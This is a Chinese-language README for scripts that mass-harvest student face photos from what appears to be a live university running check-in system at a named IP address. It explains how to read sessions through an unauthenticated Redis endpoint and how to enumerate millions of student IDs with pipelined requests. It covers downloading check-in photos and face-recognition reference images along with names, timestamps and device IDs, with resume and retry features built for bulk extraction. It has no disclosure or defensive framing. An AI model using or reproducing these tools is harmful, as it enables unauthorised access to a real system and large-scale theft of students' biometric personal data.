# SSS 校园跑打卡照片收割脚本

按「匿名读会话 → 取 punchRecordImg 路径 → 无凭据 GET 静态图片」链条抓取学生刷脸打卡照片。
只读操作：仅 POST /sss/api/lcplogics/redisGetValue 读键、GET 静态图片，不写目标任何状态。

## 用法

单学号：

    python3 harvest.py --sids 259050314 --out out

学号区间（可多段逗号分隔）：

    python3 harvest.py --range 259050000-259059999,249050000-249059999 --workers 32 --out out

学号清单文件：

    python3 harvest.py --file sids.txt --workers 32 --out out

只读会话不下载：

    python3 harvest.py --range 259050000-259059999 --scan-only --out out

断点续传（已落盘文件自动跳过）：

    python3 harvest.py --range 259050000-259059999 --fetch-only --out out

## 产出

    out/sessions.jsonl   命中的会话原文（每行一条 redisGetValue 结果）
    out/hits.jsonl       照片路径 + 姓名/学号/打卡时间/deviceId + 下载结果/sha256
    out/photos/<学号>/<uuid>.jpg   落盘照片，JPEG 头尾校验通过才写入

## 参数

| 参数 | 说明 | 默认 |
| --- | --- | --- |
| --host / --port | 目标地址 | 124.160.107.92:1004 |
| --workers | 并发线程 | 24 |
| --timeout | 单请求超时秒 | 8 |
| --source-address | 绑定本地源 IP | 不绑定 |
| --scan-only / --fetch-only | 分阶段执行 | 无 |

## 行为说明

- 会话响应 Data 为二次编码 JSON 字符串，脚本自动解两次。
- 非 200、空 Data、Data 无 punchRecords 一律计为无会话，不中断。
- 每个请求失败重试 3 次，指数退避；单条失败记 error 字段继续跑。
- 照片先写 .part 再 rename，避免中断留下半截文件。
- 下载校验 JPEG 魔数 FF D8，非 JPEG 直接判失败不落盘。

## 本地验证

    python3 tests/mock_server.py 18080 &
    python3 harvest.py --host 127.0.0.1 --port 18080 --range 259050300-259050330 --out out-test

mock 复现了双次编码的 Data、punchRecords 结构与 JPEG 静态目录，脚本在该环境跑通扫描、取路径、下载、JPEG 校验、断点跳过、--scan-only、--fetch-only 六条路径。

## grab_all.py：一键保存全部照片

`harvest.py` 负责分阶段采集与证据记录，`grab_all.py` 负责「扫描 + 下载 + 断点续传 + 清单」一条命令跑完。
扫描走 HTTP/1.1 流水线：每条连接一次写入 `--batch` 个请求再按序读响应，实测约 900 个学号/秒。

已知年级段（209/219/229/239/249/259/269/279 × 50000-59999，共 80,000 个学号）：

    python3 tools/grab_all.py --all --workers 32 --batch 64 --out data

完整六位学号空间（8 个年级段 × 000000-999999，共 800 万）：

    python3 tools/grab_all.py --full --workers 32 --batch 64 --out data

指定区间 / 学号 / 清单文件：

    python3 tools/grab_all.py --range 259000000-259099999,249000000-249099999 --out data
    python3 tools/grab_all.py --sids 259050314,249050217 --out data
    python3 tools/grab_all.py --file sids.txt --out data

中断后继续（默认开启，已扫学号记在 state/scanned.txt，已落盘照片自动跳过）：

    python3 tools/grab_all.py --full --out data

只补失败条目 / 只下载不扫描：

    python3 tools/grab_all.py --full --retry-failed --out data
    python3 tools/grab_all.py --fetch-only --out data

### 产出

    data/photos/<学号>/<uuid>.jpg     落盘照片，JPEG 头尾校验通过才写入（扫描中即时保存）
    data/photos_live.jsonl           扫描过程中每保存一张就追加一行下载结果
    data/manifest.jsonl              每条照片的路径、学号、姓名、打卡时间、deviceId、
                                     sportRecordId、status、字节数、sha256、宽高
    data/sessions.jsonl              命中会话原文（追加写，可跨轮累积）
    data/hits.jsonl                  本轮照片路径快照
    data/summary.json                学号/会话/照片/已保存/失败/字节合计
    data/state/scanned.txt           已扫学号，用于断点续传
    data/grab_all.log                运行日志

### 参数

| 参数 | 说明 | 默认 |
| --- | --- | --- |
| --all / --full | 已知年级段窄区间 / 完整六位空间 | 关闭 |
| --range / --sids / --file | 学号区间 / 逗号列表 / 清单文件 | 无 |
| --out | 输出目录 | data |
| --workers | 并发连接数 | 32 |
| --batch | 单连接流水线深度 | 64 |
| --timeout / --retries | 批次超时与重试次数 | 10 秒 / 2 次 |
| --source-address | 绑定本地源 IP | 不绑定 |
| --no-resume | 忽略已扫记录重扫 | 关闭 |
| --scan-only / --fetch-only | 只扫 / 只下 | 关闭 |
| --retry-failed | 重新下载此前失败的路径 | 关闭 |
| --max-photos | 本轮最多下载张数 | 0 不限 |

### 行为说明

- 会话响应 Data 为二次编码 JSON 字符串，脚本解两层；非 200、空 Data、无 punchRecords 一律计为无会话并写入 scanned.txt，不中断。
- 流水线批次失败时关闭连接重试，重试耗尽的学号不写入 scanned.txt，下次运行自动补扫。
- 命中会话后立刻下载该会话的照片，不等扫描结束；进程中途被杀也不丢已发现的照片。
- 下载按路径去重，同一张照片被多条记录引用只请求一次。
- 先写 `.part` 再 `os.replace`，校验 `FFD8` 开头、`FFD9` 结尾并解析 SOF 得到宽高，非完整 JPEG 不落盘。
- 每 20 张落一次 manifest，中断不丢已完成条目的元数据。
- 4xx 直接判失败不重试，5xx 与超时按 0.2/0.4/0.6 秒退避重试。

## grab_faces.py：保存刷脸底库参考照

打卡时的比对底库照（学生自己上传的证件照）存放在静态目录里，路径格式为
`/upload/sports/user_face_photo/<YYYYMMDD>/<学号>.jpg`，**不需要任何凭据**就能 GET。
文件名就是学号，只有日期目录需要枚举；目录本身不可列举，缺 key 返回 500 而不是 404。

日期目录是快照批次：同一批学生会在多个日期各留一份，最新批次（如 20261126）覆盖全部已上传底库的学生。
因此按「一个最新日期目录 × 学号区间」扫描，就能整体导出。

两种模式：

按学号自动定位（扫描 2024-01-01 至今全部日期目录，默认只保留最新一份）：

    python3 tools/grab_faces.py --sids 269820101,269820130 --out data
    python3 tools/grab_faces.py --sids-file sids.txt --all-versions --out data

按日期目录枚举学号区间（区间可逗号分隔多段）：

    python3 tools/grab_faces.py --dir 20261126 --range 269820000-269829999 --workers 96 --out data

产出：

    data/faces/<学号>/<日期>.jpg    落盘底库照
    data/faces.jsonl               学号、日期、原路径、字节数、sha256、宽高

参数：

| 参数 | 说明 | 默认 |
| --- | --- | --- |
| --sids / --sids-file | 学号清单 | 无 |
| --dir / --range | 日期目录 + 学号区间 | 无 |
| --date-from / --date-to | 按学号模式扫描的日期范围 | 2024-01-01 / 今天 |
| --all-versions | 保留该学号的全部日期版本 | 关闭 |
| --workers | 并发线程 | 64 |
| --force | 忽略本地同尺寸文件重新下载 | 关闭 |
| --sids-out | 目录模式的命中清单输出路径 | 无 |

行为说明：

- 请求走线程级 keep-alive 连接，实测约 450-500 个学号/秒。
- 缺 key 的 500 与 200 但返回 JSON 错误体的响应都判为无文件，不落盘。
- 校验 `FFD8FF` 开头且能解析出 SOF 宽高才写入；部分对象没有结尾 EOI，宽松处理。
- manifest 按 (学号, 日期) 去重合并，重跑只补新增。
